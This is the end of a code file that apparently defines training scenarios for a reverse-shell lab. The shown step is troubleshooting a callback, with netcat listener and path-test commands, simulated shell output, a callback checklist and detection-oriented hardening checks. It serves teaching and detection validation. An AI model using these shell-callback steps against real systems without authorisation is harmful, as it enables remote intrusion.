        'Change one layer and retest the same way: bind, firewall, NAT, payload, descriptors, TTY. Capture the result at each step. A working callback after five simultaneous changes teaches nothing.\n\nRecord the final working configuration and the detection events it produced.',
      http: {
        req: '$ nc -lvnp 4443        # correct bind\n$ nc -vz target 4443    # path test\n$ payload               # retest',
        res: 'callback received\nsession interactive',
      },
      vault: [
        add('shellsession', ITEM.shell({ id: 'working', name: 'Working callback', meta: 'transport · shell · TTY', value: 'listener 0.0.0.0:4443\ncallback received\ninteractive shell\nPTY allocated' })),
      ],
      tags: ['one change', 'retest', 'documentation'],
    },
    {
      from: 'target.shell', to: 'operator', badge: 'record the detection evidence', channel: 'report',
      detail:
        'A lab callback is also a detection test. Record the process tree, command line, outbound flow and any alerts. If the defender saw nothing, that is a finding.\n\nUse the same timeline to improve egress policy, process ancestry rules and service-account restrictions.',
      tags: ['detection validation', 'telemetry', 'hardening'],
    },
  ],
  notes: [
    'Verify the listener and its bind address before changing the payload.',
    'Separate path failures (timeout, refused) from payload failures (no process, no descriptors).',
    'A completed TCP handshake means the network path works; the shell or TTY is the next layer.',
    'Change one layer at a time and record the evidence.',
  ],
  config: [
    cfg('Callback checklist', [
      'Listener is running and `ss -ltnp` shows the intended address and port.',
      'Target can reach the listener; test from the target, not only from the operator.',
      'Egress policy allows the destination; NAT has a return path.',
      'Payload family matches the target runtime; quoting is correct.',
      'Descriptors 0/1/2 point at the socket; PTY is allocated if needed.',
      'Record the process, flow and alerts for detection validation.',
    ]),
  ],
  pitfalls: [
    'Debugging the payload when the listener is bound to loopback.',
    'Testing only from the operator host instead of the target network.',
    'Using a TCP listener with a UDP payload.',
    'Changing five things at once and losing the root cause.',
  ],
  productionChecks: [
    'Egress policy is default-deny and tested from the target network.',
    'Detection rules cover process ancestry and outbound flows.',
    'Service accounts cannot spawn interactive shells unnoticed.',
    'Lab findings are converted into tracked hardening actions.',
  ],
};

export const revshellScenarios = [
  revshellReverseCallback,
  revshellBindShell,
  revshellListener,
  revshellTtyUpgrade,
  revshellEncoding,
  revshellSshTunnel,
  revshellFrameworks,
  revshellDetectRespond,
  revshellTroubleshoot,
];
